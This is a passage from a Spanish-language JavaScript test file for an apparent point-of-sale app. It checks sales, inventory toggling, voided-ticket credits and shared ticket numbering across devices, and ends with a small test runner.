      var r = D.registrarVenta(
        { tipo: "venta", clienteId: "CL-1000", lineas: [linea(LP, pepsi, 4)] },
        { metodo: "Crédito" }
      );
      igual(r.avisos.length, 0, "sin aviso si nunca se cargó");
      igual(D.faltantes().length, 0, "no cuenta como faltante");
      D.recibirMercancia([{ varianteId: pepsi.v.id, cajas: 4 }], "");
      igual(D.estadoStock(pepsi.v), "agotado");
      igual(D.faltantes().length, 1);
      D.config().controlarInventario = false;
      var antes = pepsi.v.existencias,
        movs = D.movimientos().length;
      var r2 = D.registrarVenta(
        { tipo: "venta", clienteId: "CL-1000", lineas: [linea(LP, pepsi, 5)] },
        { metodo: "Crédito" }
      );
      igual(pepsi.v.existencias, antes);
      igual(D.movimientos().length, movs);
      igual(r2.venta.inventarioDescontado, false);
      igual(D.estadoStock(pepsi.v), "apagado");
      igual(D.faltantes().length, 0);
      D.config().controlarInventario = true;
      D.anularVenta(r2.venta.id);
      igual(pepsi.v.existencias, antes, "no devuelve lo que no se descontó");
      D.anularVenta(r.venta.id);
      igual(pepsi.v.existencias, antes + 4, "sí devuelve lo descontado");
    });
  }
);
prueba("aplicarAFavor(): el pago de un ticket anulado se aplica al ticket abierto", function () {
  var LP = nuevoContexto(),
    D = LP.datos;
  return D.iniciar().then(function () {
    var c = varDe(LP, "Coca-Cola");
    var a = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1003", lineas: [linea(LP, c, 1, 5000)] },
      { metodo: "Efectivo", recibido: 2000 }
    ).venta;
    D.anularVenta(a.id);
    var b = D.registrarVenta(
      { tipo: "venta", clienteId: "CL-1003", lineas: [linea(LP, c, 1, 7000)] },
      { metodo: "Crédito" }
    ).venta;
    igual(D.aFavorCliente("CL-1003"), 2000);
    igual(D.saldoVenta(b), 7000);
    igual(D.aplicarAFavor("CL-1003"), 2000);
    igual(D.saldoVenta(b), 5000);
    igual(D.aFavorCliente("CL-1003"), 0);
    igual(D.saldoCliente("CL-1003"), 5000);
  });
});
prueba("plural()", function () {
  var U = nuevoContexto().util;
  igual(U.plural(1, "parada", "paradas"), "1 parada");
  igual(U.plural(0, "pago", "pagos"), "0 pagos");
  igual(U.plural(3, "día", "días"), "3 días");
});

prueba("Numeración compartida: usa los bloques reservados y no choca entre iPads", function () {
  function ipad(desdeT, desdeR) {
    var LP = nuevoContexto(),
      D = LP.datos;
    return D.iniciar().then(function () {
      LP.sync = { encolar: function () {}, sincronizar: function () {} };
      D.vincularSync({ proyecto: "p", usuario: "u", revision: 1, pendientes: [] });
      igual(D.verProximo("ticket"), null, "sin bloque todavía");
      D.agregarRango("ticket", { desde: desdeT, hasta: desdeT + 1 });
      D.agregarRango("ticket", { desde: desdeT + 100, hasta: desdeT + 100 });
      D.agregarRango("recibo", { desde: desdeR, hasta: desdeR + 4 });
      igual(D.quedanEnRango("ticket"), 3);
      return { LP: LP, D: D };
    });
  }
  return Promise.all([ipad(30000, 2000), ipad(30050, 2050)]).then(function (dos) {
    var usados = [];
    dos.forEach(function (x) {
      var c = varDe(x.LP, "Coca-Cola");
      for (var i = 0; i < 3; i++) {
        var r = x.D.registrarVenta(
          { tipo: "venta", clienteId: "CL-1000", lineas: [linea(x.LP, c, 1)] },
          { metodo: "Efectivo", recibido: 100 }
        );
        usados.push(r.venta.ticket);
        cierto(/^REC-0\d{4}$/.test(r.pago.recibo), "recibo con formato");
      }
      igual(x.D.quedanEnRango("ticket"), 0);
      // Sin bloque: número local provisional, sin romper la venta
      var p = x.D.registrarVenta(
        { tipo: "venta", clienteId: "CL-1000", lineas: [linea(x.LP, c, 1)] },
        { metodo: "Crédito" }
      );
      cierto(p.venta.ticket > 0, "número provisional");
      cierto(x.D.huboSinRango(), "avisa que fue provisional");
    });
    igual(usados, [30000, 30001, 30100, 30050, 30051, 30150]);
    igual(new Set(usados).size, usados.length, "sin números repetidos");
    igual(dos[0].D.quedanEnRango("recibo"), 2);
  });
});

/* ---------------- Ejecutar ---------------- */
(function siguiente(i) {
  if (i >= cola.length) {
    console.log("\n" + ok + " ✓   " + mal + " ✗");
    process.exit(mal ? 1 : 0);
  }
  var nombre = cola[i][0];
  Promise.resolve()
    .then(cola[i][1])
    .then(
      function () {
        ok++;
        console.log("✓ " + nombre);
      },
      function (e) {
        mal++;
        console.log("✗ " + nombre + "\n    → " + (e && e.message));
      }
    )
    .then(function () {
      siguiente(i + 1);
    });
})(0);
